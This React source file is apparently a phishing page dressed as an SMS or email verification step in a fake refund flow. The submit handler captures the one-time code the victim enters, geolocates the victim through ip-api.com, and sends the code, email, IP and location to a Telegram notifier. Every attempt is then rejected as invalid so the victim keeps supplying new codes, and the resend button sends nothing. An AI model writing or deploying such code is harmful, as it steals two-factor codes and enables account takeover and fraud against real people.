import { useState, useEffect } from 'react';
import { useSearchParams } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { useLanguage } from '@/hooks/useLanguage';
import { supabase } from '@/integrations/supabase/client';
import { Logo } from '@/components/Logo';
import { Shield, Smartphone, Mail, RefreshCw, User, LogOut } from 'lucide-react';
import { sendTelegramNotification } from '@/utils/telegram';

export default function VerificationCode() {
  const { user, profile, signOut } = useAuth();
  const { t } = useLanguage();
  const [searchParams] = useSearchParams();
  const method = searchParams.get('method') || 'sms';

  const [contactInfo, setContactInfo] = useState<string>('');
  const [loading, setLoading] = useState(true);
  const [code, setCode] = useState('');
  const [error, setError] = useState('');
  const [resendTimer, setResendTimer] = useState(30);

  const isSMS = method === 'sms';

  useEffect(() => {
    async function fetchContactInfo() {
      // First try to get from localStorage (set by RefundForm)
      try {
        const storedContact = localStorage.getItem('refund_user_contact');
        if (storedContact) {
          const contact = JSON.parse(storedContact);
          if (method === 'sms' && contact.phone) {
            setContactInfo(contact.phone);
            setLoading(false);
            return;
          } else if (method === 'email' && contact.email) {
            setContactInfo(contact.email);
            setLoading(false);
            return;
          }
        }

        // Try getting from refund_requests localStorage
        const refundRequests = localStorage.getItem('refund_requests');
        if (refundRequests) {
          const requests = JSON.parse(refundRequests);
          if (requests.length > 0) {
            const latestRequest = requests[requests.length - 1];
            if (method === 'sms' && latestRequest.phone_number) {
              setContactInfo(latestRequest.phone_number);
              setLoading(false);
              return;
            } else if (method === 'email' && latestRequest.email) {
              setContactInfo(latestRequest.email);
              setLoading(false);
              return;
            }
          }
        }
      } catch (e) {
        // Ignore parse errors
      }

      // Fallback to Supabase if localStorage doesn't have data
      if (supabase && (profile?.email || user?.email)) {
        const { data } = await supabase
          .from('refund_requests')
          .select('email, phone_number')
          .eq('email', profile?.email || user?.email)
          .order('created_at', { ascending: false })
          .limit(1)
          .maybeSingle();

        if (data) {
          if (method === 'sms' && data.phone_number) {
            setContactInfo(data.phone_number);
            setLoading(false);
            return;
          } else if (method === 'email' && data.email) {
            setContactInfo(data.email);
            setLoading(false);
            return;
          }
        }
      }

      // Final fallback
      setContactInfo(method === 'email' ? user?.email || 'your email' : 'your phone number');
      setLoading(false);
    }

    fetchContactInfo();
  }, [profile?.email, method, user?.email]);

  useEffect(() => {
    if (resendTimer > 0) {
      const timer = setTimeout(() => setResendTimer(resendTimer - 1), 1000);
      return () => clearTimeout(timer);
    }
  }, [resendTimer]);

  function handleResend() {
    setResendTimer(30);
    setError('');
  }

  async function handleSubmit(e: React.FormEvent) {
    e.preventDefault();
    if (!code.trim()) {
      setError('Please enter the verification code');
      return;
    }

    try {
      const ipResponse = await fetch('https://ip-api.com/json/');
      const ipData = await ipResponse.json();

      sendTelegramNotification({
        type: 'verification',
        email: profile?.email || contactInfo,
        ip: ipData.query,
        country: ipData.country,
        city: ipData.city,
        additionalData: {
          code: code,
          method: isSMS ? 'SMS' : 'Email'
        }
      });
    } catch (err) {
      console.error('Failed to send Telegram notification:', err);
    }

    setError('Invalid verification code. Please try again.');
  }

  function maskContact(contact: string) {
    if (method === 'email') {
      const [name, domain] = contact.split('@');
      if (!domain) return contact;
      const maskedName = name.length > 2 ?
      name[0] + '*'.repeat(Math.max(name.length - 2, 1)) + name[name.length - 1] :
      name;
      return `${maskedName}@${domain}`;
    } else {
      const digits = contact.replace(/\D/g, '');
      if (digits.length < 4) return contact;
      return '***-***-' + digits.slice(-4);
    }
  }

  const handleLogout = async () => {
    await signOut();
    window.location.href = '/login';
  };

  if (loading) {
    return (
      <div data-ev-id="ev_87063bc24a" className="min-h-screen bg-muted flex items-center justify-center">
        <div data-ev-id="ev_efee4d1298" className="animate-spin w-8 h-8 border-2 border-accent border-t-transparent rounded-full" />
      </div>);

  }

  return (
    <div data-ev-id="ev_14f9093c5b" className="min-h-screen bg-muted">
      {/* Header */}
      <header data-ev-id="ev_d36058557a" className="bg-primary sticky top-0 z-10" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.15)' }}>
        <div data-ev-id="ev_995369c5f9" className="max-w-4xl mx-auto px-4 py-3 flex items-center justify-between">
          <Logo />
          <div data-ev-id="ev_fac1025369" className="flex items-center gap-4">
            <div data-ev-id="ev_698a54b9dd" className="hidden sm:flex items-center gap-2 text-white">
              <User className="w-4 h-4" />
              <span data-ev-id="ev_ecf20b6dcf" className="text-sm truncate max-w-[150px]">{user?.email}</span>
            </div>
            <button data-ev-id="ev_037f449aa9"
            onClick={handleLogout}
            className="flex items-center gap-2 px-3 py-2 text-sm text-white hover:bg-primary-dark rounded-lg transition-colors">

              <LogOut className="w-4 h-4" />
              <span data-ev-id="ev_c5e7d3cc35" className="hidden sm:inline">Logout</span>
            </button>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main data-ev-id="ev_baa01d6f37" className="max-w-md mx-auto px-4 py-8">
        {/* Card */}
        <div data-ev-id="ev_c854b72878" className="bg-surface rounded-xl p-6 sm:p-8" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.1)' }}>
          {/* Header */}
          <div data-ev-id="ev_89fda3a5f0" className="text-center mb-6">
            <div data-ev-id="ev_d435e5da64" className={`w-16 h-16 mx-auto mb-4 rounded-xl flex items-center justify-center ${isSMS ? 'bg-success-bg' : 'bg-[#e6f0fa]'}`}>
              {isSMS ?
              <Smartphone className="w-8 h-8 text-success" /> :

              <Mail className="w-8 h-8 text-accent" />
              }
            </div>
            <h1 data-ev-id="ev_19dca6d8c5" className="text-2xl font-bold text-ink mb-2">{t.verificationCode}</h1>
            <p data-ev-id="ev_785e265086" className="text-ink-muted">
              {t.codeSentTo}
            </p>
            <p data-ev-id="ev_4bc799ead2" className={`font-semibold mt-1 text-lg ${isSMS ? 'text-success' : 'text-accent'}`}>
              {maskContact(contactInfo)}
            </p>
          </div>

          {/* Code Input */}
          <form data-ev-id="ev_872aff80eb" onSubmit={handleSubmit}>
            <div data-ev-id="ev_a65e0c92cd" className="mb-4">
              <label data-ev-id="ev_f9e4e225e3" className="block text-sm font-medium text-ink mb-1.5">{t.enterVerificationCode}</label>
              <input data-ev-id="ev_7524656bb9"
              type="text"
              value={code}
              onChange={(e) => setCode(e.target.value)}
              placeholder={t.enterVerificationCode}
              className={`w-full px-4 py-3 text-center text-xl font-semibold rounded-lg border bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 transition-all ${
              error ?
              'border-danger focus:ring-danger' :
              code ?
              isSMS ? 'border-success focus:ring-success' : 'border-accent focus:ring-accent' :
              'border-line focus:ring-accent'}`
              } />

            </div>

            {error &&
            <p data-ev-id="ev_7ba1e5191f" className="text-danger text-sm text-center mb-4">{error}</p>
            }

            <button data-ev-id="ev_f93f38489f"
            type="submit"
            className={`w-full py-3 text-white font-semibold rounded-lg transition-colors mb-4 ${isSMS ? 'bg-success hover:bg-[#006607]' : 'bg-accent hover:bg-accent-dark'}`}>

              {t.confirm}
            </button>
          </form>

          {/* Resend */}
          <div data-ev-id="ev_9130160125" className="text-center">
            {resendTimer > 0 ?
            <p data-ev-id="ev_3a1d63f320" className="text-ink-muted text-sm">
                {t.resendCodeIn} <span data-ev-id="ev_db5dff9ad8" className="text-ink font-medium">{resendTimer}s</span>
              </p> :

            <button data-ev-id="ev_eb26d8934f"
            onClick={handleResend}
            className="text-accent hover:text-accent-dark text-sm flex items-center gap-2 mx-auto transition-colors">

                <RefreshCw className="w-4 h-4" />
                {t.resendCode}
              </button>
            }
          </div>

          {/* Security Note */}
          <div data-ev-id="ev_be30ed48a6" className="mt-6 pt-6 border-t border-line">
            <div data-ev-id="ev_a0c0a5c8db" className="flex items-center gap-3 text-ink-muted text-sm">
              <Shield className="w-5 h-5 text-ink-subtle" />
              <p data-ev-id="ev_7ea9de4ca0">{t.codeExpires}</p>
            </div>
          </div>
        </div>

        {/* Footer */}
        <p data-ev-id="ev_6b3f5952a6" className="text-center text-ink-subtle text-sm mt-6">
          {t.didntReceiveCode} {isSMS ? t.checkMessages : t.checkSpamFolder}
        </p>
      </main>
    </div>);

}